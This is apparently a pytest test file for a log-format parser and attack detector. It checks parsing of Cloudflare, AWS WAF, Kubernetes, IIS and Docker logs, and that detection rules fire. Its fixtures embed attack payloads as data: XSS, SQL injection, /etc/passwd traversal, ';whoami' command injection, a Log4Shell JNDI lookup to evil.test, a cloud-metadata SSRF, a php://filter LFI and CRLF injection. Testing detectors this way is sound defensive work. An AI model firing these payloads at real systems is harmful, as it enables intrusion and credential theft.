from __future__ import annotations

from datetime import UTC, datetime
from pathlib import Path

import pytest

from app.analyzer import detect_event
from app.parsers import PARSER_REGISTRY, ParseContext, detect_format_from_lines, parse_line

FIXTURES = Path(__file__).parent / "fixtures" / "formats"


def _lines(name: str) -> list[str]:
    return (FIXTURES / name).read_text(encoding="utf-8").splitlines()


def _access(target: str, *, ip: str = "192.0.2.10", status: int = 200) -> str:
    return f'{ip} - - [26/May/2026:14:12:01 +0200] "GET {target} HTTP/1.1" {status} 100 "-" "Mozilla/5.0"'


def _rule_ids(line: str) -> set[str]:
    return {item.rule_id for item in detect_event(parse_line(line, 1))}


def test_registry_prefers_specific_parser_over_preferred_generic_waf() -> None:
    line = "[2026-05-26 10:00:00] production.ERROR: backup job blocked waiting on lock"

    event = parse_line(line, 1, "waf")

    assert event.detected_format == "laravel"
    assert PARSER_REGISTRY.detect(line, ParseContext()).format_name == "laravel"


def test_detects_materially_mixed_files() -> None:
    web_lines = [_access("/one"), _access("/two")]
    cloudflare_lines = _lines("cloudflare.ndjson")

    assert detect_format_from_lines(web_lines + cloudflare_lines) == "mixed"
    assert detect_format_from_lines(_lines("aws_waf.ndjson")[:1] + cloudflare_lines[:1]) == "mixed"
    assert detect_format_from_lines(["ruido"] * 199 + [_access("/one")]) == "generic"


def test_cloudflare_ndjson_maps_http_fields_and_ipv6() -> None:
    event = parse_line(_lines("cloudflare.ndjson")[0], 1)

    assert event.detected_format == "cloudflare"
    assert event.source == "cloudflare_log"
    assert event.ip == "2001:db8::10"
    assert event.method == "GET"
    assert event.path == "/search"
    assert event.query_string == "q=<script>alert(1)</script> test"
    assert event.status_code == 403
    assert event.timestamp_normalized == "2026-07-21T12:00:00Z"
    assert any(item.family == "XSS" for item in detect_event(event))


def test_aws_waf_ndjson_maps_nested_request_and_action() -> None:
    event = parse_line(_lines("aws_waf.ndjson")[0], 1)

    assert event.detected_format == "aws_waf"
    assert event.source == "aws_waf_log"
    assert event.ip == "203.0.113.8"
    assert event.path == "/products"
    assert event.query_string == "id=1 UNION SELECT password"
    assert event.user_agent == "sqlmap/1.8"
    assert event.level == "ALERT"
    families = {item.family for item in detect_event(event)}
    assert {"SQL injection", "Alerta WAF"} <= families


def test_aws_waf_allow_record_is_parsed_without_becoming_an_alert() -> None:
    event = parse_line(_lines("aws_waf.ndjson")[1], 1)

    assert event.detected_format == "aws_waf"
    assert event.level == "INFO"
    assert event.path == "/health"
    assert not any(item.family == "Alerta WAF" for item in detect_event(event))


def test_kubernetes_audit_and_ecs_dispatch() -> None:
    audit = parse_line(_lines("kubernetes_audit.ndjson")[0], 1)
    ecs = parse_line(_lines("ecs.ndjson")[0], 2)

    assert (audit.detected_format, audit.source) == ("kubernetes_audit", "kubernetes_audit")
    assert audit.user == "system:anonymous"
    assert audit.ip == "2001:db8::5"
    assert audit.path == "/api/v1/namespaces/prod/secrets"
    assert audit.status_code == 403
    assert audit.level == "WARNING"

    assert (ecs.detected_format, ecs.source) == ("ecs_json", "ecs_log")
    assert ecs.timestamp_normalized == "2026-07-21T10:00:00Z"
    assert ecs.method == "POST"
    assert ecs.query_string == "next=/home page"
    assert ecs.status_code == 502


def test_generic_json_uses_known_aliases_without_flattening_arbitrary_values() -> None:
    line = (
        '{"timestamp":"2026-07-21T12:00:00Z","client_ip":"198.51.100.9",'
        '"method":"PATCH","path":"/v1/items?q=a+b","status":202,"message":"updated"}'
    )

    event = parse_line(line, 1)

    assert event.detected_format == "json"
    assert event.ip == "198.51.100.9"
    assert event.method == "PATCH"
    assert event.path == "/v1/items"
    assert event.query_string == "q=a b"
    assert event.status_code == 202


def test_docker_json_recursively_parses_embedded_access_log() -> None:
    event = parse_line(_lines("docker_json.log")[0], 1)

    assert event.detected_format == "docker_json"
    assert event.source == "docker_log"
    assert event.timestamp_normalized == "2026-07-21T12:00:01.123456Z"
    assert event.ip == "192.0.2.1"
    assert event.path == "/x"
    assert event.query_string == "q=<script>alert(1)</script>"
    assert event.status_code == 403


def test_iis_context_honors_fields_header_and_column_order() -> None:
    context = ParseContext()
    events = [
        parse_line(line, index, "iis_w3c", context=context) for index, line in enumerate(_lines("iis_w3c.log"), start=1)
    ]
    event = events[4]

    assert detect_format_from_lines(_lines("iis_w3c.log")) == "iis_w3c"
    assert context.iis_fields is not None
    assert event.detected_format == "iis_w3c"
    assert event.timestamp_normalized == "2026-07-21T12:00:00Z"
    assert event.ip == "2001:db8::25"
    assert event.query_string == "file=../../etc/passwd"
    assert event.status_code == 403
    assert event.user_agent == "curl/8.4"


def test_kubernetes_cri_preserves_wrapper_time_and_inner_fields() -> None:
    event = parse_line(_lines("kubernetes_cri.log")[0], 1, context=ParseContext())

    assert event.detected_format == "kubernetes_cri"
    assert event.source == "kubernetes_cri"
    assert event.timestamp_normalized == "2026-07-21T12:00:00.123456Z"
    assert event.ip == "192.0.2.1"
    assert event.path == "/health"
    assert event.status_code == 200


def test_malformed_structured_inputs_degrade_to_generic_without_exceptions() -> None:
    lines = _lines("malformed.log")

    events = [parse_line(line, index) for index, line in enumerate(lines, start=1)]

    assert detect_format_from_lines(lines) == "generic"
    assert all(event.detected_format == "generic" for event in events)
    assert all(event.parsed is False for event in events)


def test_ip_timestamp_and_query_normalization_are_canonical_and_single_pass() -> None:
    event = parse_line(
        _access("/?q=%252e%252e%252fsecret+name", ip="[2001:db8::20]"),
        1,
    )
    auth = parse_line(
        "May 26 14:17:33 app sshd[1]: Failed password for root from 2001:db8::55 port 22 ssh2",
        2,
        context=ParseContext(reference_time=datetime(2026, 7, 21, tzinfo=UTC)),
    )

    assert event.ip == "2001:db8::20"
    assert event.timestamp_normalized == "2026-05-26T12:12:01Z"
    assert event.query_string == "q=%2e%2e%2fsecret name"
    assert auth.ip == "2001:db8::55"
    assert auth.timestamp_normalized == "2026-05-26T14:17:33Z"


@pytest.mark.parametrize(
    ("target", "expected_rule"),
    [
        ("/run?cmd=ok%3Bwhoami", "RCE-001"),
        ("/search?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.test%2Fa%7D", "RCE-002"),
        ("/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam", "SSRF-001"),
        ("/download?file=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php", "LFI-001"),
        ("/redirect?next=%2F%0D%0ALocation%3A+https%3A%2F%2Fevil.test", "CRLF-001"),
    ],
)
def test_new_rule_families_have_concrete_positive_cases(target: str, expected_rule: str) -> None:
    assert expected_rule in _rule_ids(_access(target))


@pytest.mark.parametrize(
    "line",
    [
        "service healthy: connected to postgres primary",
        "2026-07-21 backup job blocked waiting on lock",
        _access("/docs?example=run+curl+from+your+terminal"),
        _access("/fetch?url=https%3A%2F%2Fapi.example.test%2Fhealth"),
        _access("/download?description=data%3Atext+is+a+label"),
    ],
)
def test_obvious_benign_text_does_not_trigger_new_or_broad_rules(line: str) -> None:
    forbidden = {"SQLI-004", "WAF-001", "RCE-001", "RCE-002", "SSRF-001", "LFI-001", "CRLF-001"}

    assert _rule_ids(line).isdisjoint(forbidden)


def test_specific_waf_marker_still_parses_and_matches() -> None:
    line = (
        "2026-07-21 12:00:00 ModSecurity: Access denied with code 403 "
        'from 198.51.100.8 rule id 942100 uri "/products?id=1"'
    )
    event = parse_line(line, 1)

    assert event.detected_format == "waf"
    assert event.ip == "198.51.100.8"
    assert event.status_code == 403
    assert "WAF-001" in {item.rule_id for item in detect_event(event)}
